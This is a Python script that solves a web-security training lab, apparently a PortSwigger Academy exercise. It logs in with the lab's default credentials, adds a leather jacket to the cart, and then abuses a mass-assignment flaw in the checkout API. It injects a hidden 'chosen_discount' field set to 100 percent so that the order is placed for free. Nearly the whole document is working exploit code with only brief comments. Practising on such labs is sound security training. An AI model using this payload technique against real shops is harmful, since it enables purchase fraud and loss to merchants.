import requests
from bs4 import BeautifulSoup
import json

# Set the target lab site URL
site = '0a2d0062038e6c5d8032800b0029000c.web-security-academy.net'
# Create a session to maintain cookies across requests
s = requests.Session()

# Login
# Build the login page URL
login_url = f'https://{site}/login'
# Get the login page to extract CSRF token
login_page = s.get(login_url)
# Parse the HTML response to find elements
soup = BeautifulSoup(login_page.text, 'html.parser')
# Find the CSRF token input field
csrf_input = soup.find('input', {'name': 'csrf'})
# Prepare login credentials
login_data = {'username': 'wiener', 'password': 'peter'}
# Add CSRF token to login data if found
if csrf_input:
   login_data['csrf'] = csrf_input['value']
# Submit login form to authenticate
s.post(login_url, data=login_data)

# Add jacket to cart
# Send POST request to add the leather jacket (product ID 1) to shopping cart
s.post(f'https://{site}/cart', data={'productId': '1', 'redir': 'PRODUCT', 'quantity': '1'})

# Sketchiest Line
# Exploit mass assignment to get 100% discount
# Prepare JSON payload with hidden chosen_discount parameter set to 100% off
checkout_data = {
   "chosen_discount": {"percentage": 100},
   "chosen_products": [{"product_id": "1", "quantity": 1}]
}
# Send POST request to checkout API with mass assignment payload to complete purchase with discount
checkout_resp = s.post(f'https://{site}/api/checkout', json=checkout_data)
# Check if order was successfully placed by looking for confirmation message
print("Order placed:", "order_confirmation" in checkout_resp.text.lower())
